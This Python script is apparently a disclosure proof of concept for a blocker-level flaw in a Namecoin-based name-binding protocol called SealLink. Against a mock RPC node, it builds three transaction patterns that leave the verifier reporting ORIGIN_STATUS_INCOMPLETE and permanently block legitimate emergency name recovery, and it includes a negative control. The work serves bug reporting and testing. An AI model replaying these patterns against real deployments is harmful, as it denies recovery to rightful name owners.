#!/usr/bin/env python3
"""PoC B-01 [BLOCKER]: Complete Bypass of D22-FIX-03 (R21-3 B-03) — Zero-Extra-Name B_1 Self-Change
or Throwaway 0x7100 Decoy 0x13 Permanently Bricks ColdNamecoinObserver -> Tier1Verifier
(ORIGIN_STATUS_INCOMPLETE), Permanently Killing 0x0c Emergency Recovery!

Target: SealLink v1.0.0-draft.22 @ commit 20750efe02d677e7ec7922bb781577bebe9f4c81
Root Cause:
  1. tools/seallink_verifier.py:6797-6861 (`_validate_0x13_onchain`, `cand_non_b1_inputs`):
     D22-FIX-03 only excludes `non_b1_inputs` whose prevout tx has `version != 0x7100` or lacks ANY
     `NAME_FIRSTUPDATE`/`NAME_UPDATE` output matching `pv_spk_hex`. It FAILS to:
       (a) exclude name outputs belonging to `active_name` (`B_1` itself — self-rebind is impossible!);
       (b) compare the candidate input's name bytes against `b2_reg`'s name bytes when `b2_tx` is present.
  2. tools/nc_rpc_adapter.py:2238-2351 (`_resolve_actionable_tracked_0x13`):
     Fetches `b2_txd = getrawtransaction(b2_tid)`, proves `0x13` is unconsented (`matched_offer_tx is None`,
     or `b2_txd` is not even a `NAME_FIRSTUPDATE` such as a coinbase tx), returns `None`, and DISCARDS
     `b2_txd` without putting it into `collected_txs` (`chain["txs"]`) or `absent_txids`.
  3. tools/nc_rpc_adapter.py:1259 omits `"version"` on `funding_prevouts` stubs; and
     tools/nc_rpc_adapter.py:5622 (`self_test #32`) erroneously set `value=_v_oid22` instead of `value=b"{}"`
     on `_tx_b1_13`, short-circuiting at `seallink_verifier.py:6737` before ever testing `cand_non_b1_inputs`.

Exploit Vectors (ALL executed end-to-end through ColdNamecoinObserver.build_chain_view -> Tier1Verifier.verify_origin_and_status
with strict Draft 2020-12 JSON Schema validation enabled):
  - NEGATIVE CONTROL (`plain_fee`): Thief spends B_1 + plain version=2 wallet fee input -> D22-FIX-03
    filters it cleanly; 0x0c emergency recovery succeeds (`err=None`, `active=id/alice-rec`).
  - EXPLOIT 1 (`self_change`, ZERO extra names): Thief sends ONE prior `NAME_UPDATE` on B_1 with
    standard change `vout 1` (same P2WPKH SPK as B_1), then ONE `0x13` spending B_1 (`vout 0`) +
    B_1's OWN change (`vout 1`), pointing `b2_reg` at ANY stranger `NAME_FIRSTUPDATE` ->
    `ORIGIN_STATUS_INCOMPLETE` FOREVER (kills matured 0x0c recovery!).
  - EXPLOIT 2 (`self_change_coinbase`, ZERO extra names, non-name target): Same B_1 self-change
    pointing `b2_reg` at block-1 coinbase tx -> `ORIGIN_STATUS_INCOMPLETE` FOREVER!
  - EXPLOIT 3 (`thief_decoy`, throwaway 0x7100 name): Thief spends B_1 + coin `vout 1` from a
    throwaway `0x7100` `NAME_UPDATE` (`id/thief-decoy`) whose SPK matches `id/thief-decoy` ->
    `ORIGIN_STATUS_INCOMPLETE` FOREVER!
"""
from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from nc_rpc_adapter import ColdNamecoinObserver
from seallink_verifier import ChainView, Tier1Verifier

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
DUMMY_DER = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict[str, Any]:
    sk = hashlib.sha256(f"sk:{label}".encode("utf-8")).digest()
    cpk = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "cpk": cpk, "xonly": xonly, "owner_pol": owner_pol, "spk": spk, "role_pol": {"m": 1, "pks": [xonly]}}


def sign_env(payload: dict[str, Any], k: dict[str, Any]) -> dict[str, Any]:
    sig = sl.schnorr_sign(sl.signing_digest(payload), k["sk"])
    return {"payload": payload, "signatures": {"policy": k["role_pol"], "sigs": [{"pk": k["xonly"], "sig": sig}]}}


def rpc_tx(
    txid: str,
    height: int,
    block_time: int,
    tip_h: int,
    vin: list[dict[str, Any]],
    vout: list[dict[str, Any]],
    version: int = 2,
) -> dict[str, Any]:
    return {
        "txid": txid,
        "hash": txid,
        "version": version,
        "size": 250,
        "vsize": 180,
        "locktime": 0,
        "vin": vin,
        "vout": vout,
        "blockhash": bh(height),
        "confirmations": tip_h - height + 1,
        "blocktime": block_time,
        "time": block_time,
    }


def vout_entry(n: int, spk_hex: str, value: float = 0.0001) -> dict[str, Any]:
    return {"value": value, "value_sat": int(round(value * 1e8)), "n": n, "scriptPubKey": {"hex": spk_hex}}


def vin_entry(prev_txid: str, prev_vout: int, witness: list[str]) -> dict[str, Any]:
    return {"txid": prev_txid, "vout": prev_vout, "scriptSig": {"hex": ""}, "txinwitness": witness, "sequence": 0xFFFFFFFF}


class MockRPC:
    """Minimal Namecoin Core v28.0 JSON-RPC mock implementing every method ColdNamecoinObserver calls."""

    def __init__(self, *, mode: str) -> None:
        self.mode = mode
        self.tip_h = 750000
        self.now = 1770000000
        self.btimes = {h: self.now - (self.tip_h - h) * 600 for h in range(748000, self.tip_h + 1)}
        self.txs: dict[str, dict[str, Any]] = {}
        self.txouts: dict[tuple[str, int], dict[str, Any]] = {}
        self.name_history: dict[str, list[dict[str, Any]]] = {}
        self.name_show: dict[str, dict[str, Any]] = {}
        self.blocks_txs: dict[str, list[str]] = {}

        # Keys
        self.k_gov_o = kp("gov-owner")
        self.k_gov_c = kp("gov-cred")
        self.k_alice_1 = kp("alice-b1-stolen")
        self.k_alice_2 = kp("alice-b2-rec")
        self.k_alice_init = kp("alice-init-xonly")
        self.k_disp = kp("alice-disposer")
        self.k_arb = kp("alice-arbiter")
        self.k_status = kp("alice-status")
        self.k_bind = kp("alice-bind")
        self.k_stranger = kp("stranger-b2")
        self.k_fee = kp("thief-fee-utxo")
        self.k_decoy = kp("thief-decoy-owner")

        rec_pol = {"kind": "branch", "template": "both_of_2", "keys": dict(zip(["a", "b"], sorted([self.k_disp["cpk"], self.k_arb["cpk"]])))}
        rec_spk_b, rec_ws_b = sl.compile_script_policy(rec_pol)
        rec_spk = rec_spk_b.hex()
        rec_ws_hex = rec_ws_b.hex()

        # Coinbase funding tx (also used as non-name b2_reg target in self_change_coinbase)
        tx_fund = h32("fund-coinbase")
        self._add_tx(
            rpc_tx(
                tx_fund,
                748000,
                self.btimes[748000],
                self.tip_h,
                [{"coinbase": "01020304", "sequence": 0xFFFFFFFF}],
                [
                    vout_entry(0, self.k_gov_o["spk"], 1.0),
                    vout_entry(1, self.k_alice_1["spk"], 1.0),
                    vout_entry(2, self.k_alice_2["spk"], 1.0),
                    vout_entry(3, self.k_fee["spk"], 1.0),
                    vout_entry(4, self.k_stranger["spk"], 1.0),
                    vout_entry(5, self.k_decoy["spk"], 1.0),
                ],
            )
        )

        # Separate unrelated coinbase tx (like mainnet block-1 coinbase — never in Alice's wallet!)
        tx_other_cb = h32("unrelated-block1-coinbase")
        self._add_tx(
            rpc_tx(
                tx_other_cb,
                748001,
                self.btimes[748001],
                self.tip_h,
                [{"coinbase": "01020305", "sequence": 0xFFFFFFFF}],
                [vout_entry(0, self.k_stranger["spk"], 50.0)],
            )
        )

        # 1. Origin certifier id/gov
        gov_new = h32("gov-new")
        gov_reg = h32("gov-reg")
        gov_val_b = json.dumps({"link": {"cred": self.k_gov_c["xonly"]}}, separators=(",", ":"), sort_keys=True).encode()
        gov_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(self.k_gov_o["spk"]), hash20=b"\xaa" * 20).hex()
        gov_reg_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(self.k_gov_o["spk"]), name=b"id/gov", rand=b"\x01" * 20, value=gov_val_b).hex()
        self._add_tx(rpc_tx(gov_new, 748050, self.btimes[748050], self.tip_h, [vin_entry(tx_fund, 0, [DUMMY_DER, self.k_gov_o["cpk"]])], [vout_entry(0, gov_new_spk)], version=0x7100))
        self._add_tx(rpc_tx(gov_reg, 748100, self.btimes[748100], self.tip_h, [vin_entry(gov_new, 0, [DUMMY_DER, self.k_gov_o["cpk"]])], [vout_entry(0, gov_reg_spk)], version=0x7100))
        self._add_name_event("id/gov", gov_reg, 0, 748100, gov_val_b.decode(), is_tip=True)

        # 2. Alice's origin seals + 0x09 origin anchor
        seals_tx = h32("alice-seals")
        self._add_tx(
            rpc_tx(
                seals_tx,
                748120,
                self.btimes[748120],
                self.tip_h,
                [vin_entry(tx_fund, 1, [DUMMY_DER, self.k_alice_1["cpk"]])],
                [
                    vout_entry(0, self.k_bind["spk"]),
                    vout_entry(1, self.k_status["spk"]),
                    vout_entry(2, rec_spk),
                ],
            )
        )
        orig_p = {
            "type": "seallink-origin/1",
            "network": "main",
            "genesis": GENESIS,
            "origin_class": "organization",
            "issuer": {
                "name": "id/gov",
                "registration": {"txid": gov_reg, "vout": 0},
                "owner_policy": self.k_gov_o["owner_pol"],
                "role_policy": self.k_gov_c["role_pol"],
            },
            "request_sha256": h32("alice-req"),
            "subject_initial_key": self.k_alice_init["xonly"],
            "binding_seal": {"txid": seals_tx, "vout": 0, "script_policy": self.k_bind["owner_pol"]},
            "status_seal": {"txid": seals_tx, "vout": 1, "script_policy": self.k_status["owner_pol"]},
            "claims": {"intended_name": "id/alice", "intended_owner_policy": self.k_alice_1["owner_pol"]},
            "name_recovery": {
                "mode": "dual_party_delayed",
                "disposer_pk": self.k_disp["cpk"],
                "arbiter_pk": self.k_arb["cpk"],
                "recovery_seal": {"txid": seals_tx, "vout": 2, "script_policy": rec_pol},
                "delay_blocks": 144,
            },
        }
        orig_env = sign_env(orig_p, self.k_gov_c)
        orig_id = sl.object_id(orig_p)
        orig_tx = h32("alice-orig-0x09")
        self._add_tx(
            rpc_tx(
                orig_tx,
                748130,
                self.btimes[748130],
                self.tip_h,
                [vin_entry(tx_fund, 0, [DUMMY_DER, self.k_gov_o["cpk"]])],
                [vout_entry(0, sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex(), 0.0)],
            )
        )

        # 3. Alice's original name B_1 = id/alice (bound to origin_id)
        b1_new = h32("alice-b1-new")
        b1_reg = h32("alice-b1-reg")
        b1_val_b = json.dumps({"link": {"origin": orig_id}}, separators=(",", ":"), sort_keys=True).encode()
        b1_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(self.k_alice_1["spk"]), hash20=b"\xbb" * 20).hex()
        b1_reg_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(self.k_alice_1["spk"]), name=b"id/alice", rand=b"\x02" * 20, value=b1_val_b).hex()
        self._add_tx(rpc_tx(b1_new, 748140, self.btimes[748140], self.tip_h, [vin_entry(tx_fund, 1, [DUMMY_DER, self.k_alice_1["cpk"]])], [vout_entry(0, b1_new_spk)], version=0x7100))
        self._add_tx(rpc_tx(b1_reg, 748160, self.btimes[748160], self.tip_h, [vin_entry(b1_new, 0, [DUMMY_DER, self.k_alice_1["cpk"]])], [vout_entry(0, b1_reg_spk)], version=0x7100))
        self._add_name_event("id/alice", b1_reg, 0, 748160, b1_val_b.decode(), is_tip=True)

        b1_nb = {
            "type": "seallink-name-binding/1",
            "network": "main",
            "genesis": GENESIS,
            "origin_id": orig_id,
            "seq": 1,
            "binding_mode": "initial",
            "name": "id/alice",
            "registration": {"txid": b1_reg, "vout": 0},
            "owner_policy": self.k_alice_1["owner_pol"],
        }
        b1_bind_tx = h32("alice-b1-bind-0x0c")
        self._add_tx(
            rpc_tx(
                b1_bind_tx,
                748165,
                self.btimes[748165],
                self.tip_h,
                [vin_entry(seals_tx, 0, [DUMMY_DER, self.k_bind["cpk"]])],
                [vout_entry(0, sl.encode_opreturn(0x0C, sl.object_id(b1_nb), reg_txid_hex=b1_reg, reg_vout=0).hex(), 0.0)],
            )
        )

        # 4. Unrelated confirmed SegWit stranger NAME_FIRSTUPDATE (id/stranger — zero consent!)
        st_new = h32("stranger-new")
        st_reg = h32("stranger-reg")
        st_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(self.k_stranger["spk"]), hash20=b"\xcc" * 20).hex()
        st_reg_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(self.k_stranger["spk"]), name=b"id/stranger", rand=b"\x03" * 20, value=b"{}").hex()
        self._add_tx(rpc_tx(st_new, 748170, self.btimes[748170], self.tip_h, [vin_entry(tx_fund, 4, [DUMMY_DER, self.k_stranger["cpk"]])], [vout_entry(0, st_new_spk)], version=0x7100))
        self._add_tx(rpc_tx(st_reg, 748180, self.btimes[748180], self.tip_h, [vin_entry(st_new, 0, [DUMMY_DER, self.k_stranger["cpk"]])], [vout_entry(0, st_reg_spk)], version=0x7100))
        self._add_name_event("id/stranger", st_reg, 0, 748180, "{}", is_tip=True)

        # 5. Thief compromises B_1 owner key and broadcasts unconsented 0x13 depending on `mode`:
        b1_tip_tx = b1_reg
        target_b2_txid = tx_other_cb if mode == "self_change_coinbase" else st_reg
        op13_spk = sl.encode_opreturn(0x13, orig_id, b2_reg_txid_hex=target_b2_txid, b2_reg_vout=0, delay_blocks=144).hex()
        b1_13_spk = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(self.k_alice_1["spk"]), name=b"id/alice", value=b"{}").hex()
        b1_13_tx = h32(f"thief-0x13-{mode}")

        if mode == "plain_fee":
            # NEGATIVE CONTROL: ordinary non-name version=2 wallet fee UTXO (filtered by D22-FIX-03)
            extra_in = vin_entry(tx_fund, 3, [DUMMY_DER, self.k_fee["cpk"]])
        elif mode in ("self_change", "self_change_coinbase"):
            # EXPLOIT 1 & 2 (ZERO EXTRA NAMES): Prior NAME_UPDATE on B_1 creating standard change vout 1
            # with the SAME SPK as B_1's name output, then 0x13 spends B_1 (vout 0) + B_1's own change (vout 1)!
            b1_u1_tx = h32(f"b1-u1-change-{mode}")
            b1_u1_spk = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(self.k_alice_1["spk"]), name=b"id/alice", value=b1_val_b).hex()
            self._add_tx(
                rpc_tx(
                    b1_u1_tx,
                    748200,
                    self.btimes[748200],
                    self.tip_h,
                    [vin_entry(b1_reg, 0, [DUMMY_DER, self.k_alice_1["cpk"]])],
                    [
                        vout_entry(0, b1_u1_spk, 0.0001),
                        vout_entry(1, self.k_alice_1["spk"], 0.01),  # Standard wallet change on same B_1 0x7100 tx!
                    ],
                    version=0x7100,
                )
            )
            self._add_name_event("id/alice", b1_u1_tx, 0, 748200, b1_val_b.decode(), is_tip=True)
            b1_tip_tx = b1_u1_tx
            extra_in = vin_entry(b1_u1_tx, 1, [DUMMY_DER, self.k_alice_1["cpk"]])
        elif mode == "thief_decoy":
            # EXPLOIT 3: Throwaway 0x7100 NAME_FIRSTUPDATE (`id/thief-decoy`) with change coin vout 1 matching its SPK!
            dc_new = h32("decoy-new")
            dc_reg = h32("decoy-reg")
            dc_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(self.k_decoy["spk"]), hash20=b"\xdd" * 20).hex()
            dc_reg_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(self.k_decoy["spk"]), name=b"id/thief-decoy", rand=b"\x04" * 20, value=b"{}").hex()
            self._add_tx(rpc_tx(dc_new, 748190, self.btimes[748190], self.tip_h, [vin_entry(tx_fund, 5, [DUMMY_DER, self.k_decoy["cpk"]])], [vout_entry(0, dc_new_spk)], version=0x7100))
            self._add_tx(
                rpc_tx(
                    dc_reg,
                    748200,
                    self.btimes[748200],
                    self.tip_h,
                    [vin_entry(dc_new, 0, [DUMMY_DER, self.k_decoy["cpk"]])],
                    [
                        vout_entry(0, dc_reg_spk, 0.0001),
                        vout_entry(1, self.k_decoy["spk"], 0.01),  # Change coin on throwaway 0x7100 name tx!
                    ],
                    version=0x7100,
                )
            )
            self._add_name_event("id/thief-decoy", dc_reg, 0, 748200, "{}", is_tip=True)
            extra_in = vin_entry(dc_reg, 1, [DUMMY_DER, self.k_decoy["cpk"]])
        else:
            raise ValueError(mode)

        self._add_tx(
            rpc_tx(
                b1_13_tx,
                748250,
                self.btimes[748250],
                self.tip_h,
                [
                    vin_entry(b1_tip_tx, 0, [DUMMY_DER, self.k_alice_1["cpk"]]),
                    extra_in,
                ],
                [
                    vout_entry(0, b1_13_spk, 0.0001),
                    vout_entry(1, op13_spk, 0.0),
                ],
                version=0x7100,
            )
        )
        self._add_name_event("id/alice", b1_13_tx, 0, 748250, "{}", is_tip=True)

        # 6. Alice + Arbiter execute and mature a 100% legitimate 0x0c emergency recovery to id/alice-rec!
        b2_new = h32("alice-rec-new")
        b2_reg = h32("alice-rec-reg")
        b2_val_b = json.dumps({"link": {"origin": orig_id}}, separators=(",", ":"), sort_keys=True).encode()
        b2_new_spk = sl.encode_name_output("NAME_NEW", bytes.fromhex(self.k_alice_2["spk"]), hash20=b"\xee" * 20).hex()
        b2_reg_spk = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(self.k_alice_2["spk"]), name=b"id/alice-rec", rand=b"\x05" * 20, value=b2_val_b).hex()
        self._add_tx(rpc_tx(b2_new, 748300, self.btimes[748300], self.tip_h, [vin_entry(tx_fund, 2, [DUMMY_DER, self.k_alice_2["cpk"]])], [vout_entry(0, b2_new_spk)], version=0x7100))
        self._add_tx(rpc_tx(b2_reg, 748350, self.btimes[748350], self.tip_h, [vin_entry(b2_new, 0, [DUMMY_DER, self.k_alice_2["cpk"]])], [vout_entry(0, b2_reg_spk)], version=0x7100))
        self._add_name_event("id/alice-rec", b2_reg, 0, 748350, b2_val_b.decode(), is_tip=True)

        b2_nb = {
            "type": "seallink-name-binding/1",
            "network": "main",
            "genesis": GENESIS,
            "origin_id": orig_id,
            "seq": 2,
            "binding_mode": "recovery",
            "supersedes_binding_id": sl.object_id(b1_nb),
            "name": "id/alice-rec",
            "registration": {"txid": b2_reg, "vout": 0},
            "owner_policy": self.k_alice_2["owner_pol"],
            "next_recovery_policy": rec_pol,
            "next_recovery_vout": 1,
        }
        rec_0x0c_tx = h32("alice-0x0c-recovery")
        op0c_spk = sl.encode_opreturn(0x0C, sl.object_id(b2_nb), reg_txid_hex=b2_reg, reg_vout=0).hex()
        self._add_tx(
            rpc_tx(
                rec_0x0c_tx,
                748400,
                self.btimes[748400],
                self.tip_h,
                [vin_entry(seals_tx, 2, ["", DUMMY_DER, DUMMY_DER, rec_ws_hex])],
                [
                    vout_entry(0, op0c_spk, 0.0),
                    vout_entry(1, rec_spk, 0.0001),
                ],
            )
        )

        self.gov_pin = {"name": "id/gov", "registration": {"txid": gov_reg, "vout": 0}}
        self.origin_bundle = {
            "origin": orig_env,
            "origin_anchor_txid": orig_tx,
            "name_binding": b1_nb,
            "name_binding_txid": b1_bind_tx,
            "recovery_bindings": [b2_nb],
        }
        self.rec_0x0c_tx = rec_0x0c_tx
        self.b2_reg = b2_reg
        self.b1_13_tx = b1_13_tx

    def _add_tx(self, tx: dict[str, Any]) -> None:
        tid = tx["txid"]
        self.txs[tid] = tx
        self.blocks_txs.setdefault(tx["blockhash"], []).append(tid)
        for inp in tx["vin"]:
            if "txid" in inp:
                self.txouts.pop((inp["txid"], inp["vout"]), None)
        for out in tx["vout"]:
            self.txouts[(tid, out["n"])] = {"bestblock": bh(self.tip_h), "confirmations": tx["confirmations"], "value": out["value"], "scriptPubKey": out["scriptPubKey"]}

    def _add_name_event(self, name: str, txid: str, vout: int, height: int, value: str, *, is_tip: bool) -> None:
        ev = {"name": name, "value": value, "txid": txid, "vout": vout, "height": height, "expires_in": 35000, "expired": False}
        self.name_history.setdefault(name, []).append(ev)
        if is_tip:
            self.name_show[name] = ev

    def __call__(self, method: str, *params: Any) -> Any:
        if method == "getblockchaininfo":
            return {"chain": "main", "blocks": self.tip_h, "headers": self.tip_h, "bestblockhash": bh(self.tip_h), "mediantime": self.now - 300, "time": self.now, "initialblockdownload": False, "verificationprogress": 1.0}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": self.tip_h}}
        if method == "getblockcount":
            return self.tip_h
        if method == "getblockhash":
            h_q = int(params[0])
            return GENESIS if h_q == 0 else bh(h_q)
        if method == "getblockheader":
            h_str = params[0]
            h = next(k for k in self.btimes if bh(k) == h_str)
            return {"hash": h_str, "height": h, "time": self.btimes[h], "mediantime": self.btimes[h] - 300, "confirmations": self.tip_h - h + 1, "previousblockhash": bh(h - 1) if h > 748000 else "00" * 32}
        if method == "getblock":
            h_str = params[0]
            h = next(k for k in self.btimes if bh(k) == h_str)
            tids = self.blocks_txs.get(h_str, [])
            tx_list = [self.txs[t] for t in tids] if (len(params) > 1 and params[1] == 2) else tids
            return {"hash": h_str, "height": h, "time": self.btimes[h], "mediantime": self.btimes[h] - 300, "confirmations": self.tip_h - h + 1, "tx": tx_list}
        if method == "getrawmempool":
            return []
        if method == "getrawtransaction":
            tid = params[0]
            if tid not in self.txs:
                raise RuntimeError(f"RPC error -5: No such mempool or blockchain transaction: {tid}")
            return self.txs[tid]
        if method == "gettxout":
            return self.txouts.get((params[0], int(params[1])))
        if method == "name_history":
            return list(self.name_history.get(params[0], []))
        if method == "name_show":
            if params[0] not in self.name_show:
                raise RuntimeError(f"name not found: {params[0]}")
            return self.name_show[params[0]]
        raise RuntimeError(f"Unsupported RPC method: {method} {params}")


def run_scenario(mode: str) -> tuple[bool, str | None, str | None, bool]:
    rpc = MockRPC(mode=mode)
    obs = ColdNamecoinObserver(
        rpc,
        [("peer-a", rpc)],
        network="main",
        clock_mode="operational",
        clock_now_fn=lambda: rpc.now,
        credible_utc_interval_fn=lambda: (rpc.now - 5, rpc.now + 5),
    )
    cv_raw = obs.build_chain_view(
        wire_objects=[rpc.origin_bundle],
        extra_txids=[rpc.rec_0x0c_tx],
    )
    cv = ChainView(cv_raw)
    v = Tier1Verifier("main", GENESIS, trusted_origin_issuer_pins=[rpc.gov_pin], enforce_schemas=True, require_jsonschema=True)
    state, err = v.verify_origin_and_status(rpc.origin_bundle, cv)
    active = state["binding"]["name"] if isinstance(state, dict) and isinstance(state.get("binding"), dict) else None
    b2_mat = (rpc.b2_reg in cv.raw["txs"]) and (h32("stranger-reg") in cv.raw["txs"])
    return bool(cv.raw.get("node_reachable")), err, active, b2_mat


def main() -> None:
    print("=== PoC B-01 [BLOCKER]: D22-FIX-03 Bypass (B_1 Self-Change & Throwaway 0x7100 Decoy 0x13) ===")

    # NEGATIVE CONTROL: Plain version=2 wallet fee input is properly filtered by D22-FIX-03
    reach_neg, err_neg, active_neg, _ = run_scenario("plain_fee")
    print(f"[NEGATIVE CONTROL: plain_fee (v2 wallet UTXO)]  node_reachable={reach_neg} | err={err_neg} | active={active_neg}")
    assert reach_neg is True and err_neg is None and active_neg == "id/alice-rec", (
        f"Negative control failed: reach={reach_neg} err={err_neg} active={active_neg}"
    )

    # POSITIVE EXPLOIT 1: ZERO extra names — B_1's own prior NAME_UPDATE change vout 1 pointing to stranger NAME_FIRSTUPDATE
    reach_1, err_1, active_1, _ = run_scenario("self_change")
    print(f"[EXPLOIT 1: self_change (0 extra names)]        node_reachable={reach_1} | err={err_1} | active={active_1}")
    assert reach_1 is True and err_1 == "ORIGIN_STATUS_INCOMPLETE" and active_1 is None, (
        f"Exploit 1 did not reproduce: reach={reach_1} err={err_1} active={active_1}"
    )

    # POSITIVE EXPLOIT 2: ZERO extra names — B_1 self-change pointing to block-1 coinbase (not even a name tx!)
    reach_2, err_2, active_2, _ = run_scenario("self_change_coinbase")
    print(f"[EXPLOIT 2: self_change_coinbase (non-name b2)] node_reachable={reach_2} | err={err_2} | active={active_2}")
    assert reach_2 is True and err_2 == "ORIGIN_STATUS_INCOMPLETE" and active_2 is None, (
        f"Exploit 2 did not reproduce: reach={reach_2} err={err_2} active={active_2}"
    )

    # POSITIVE EXPLOIT 3: Throwaway 0x7100 decoy name (`id/thief-decoy`) change vout 1
    reach_3, err_3, active_3, _ = run_scenario("thief_decoy")
    print(f"[EXPLOIT 3: thief_decoy (0x7100 decoy coin)]    node_reachable={reach_3} | err={err_3} | active={active_3}")
    assert reach_3 is True and err_3 == "ORIGIN_STATUS_INCOMPLETE" and active_3 is None, (
        f"Exploit 3 did not reproduce: reach={reach_3} err={err_3} active={active_3}"
    )

    print("B-01 REPRODUCED SUCCESSFULLY (3/3 bypasses brick 0x0c recovery with ORIGIN_STATUS_INCOMPLETE; negative control recovers id/alice-rec).")


if __name__ == "__main__":
    main()
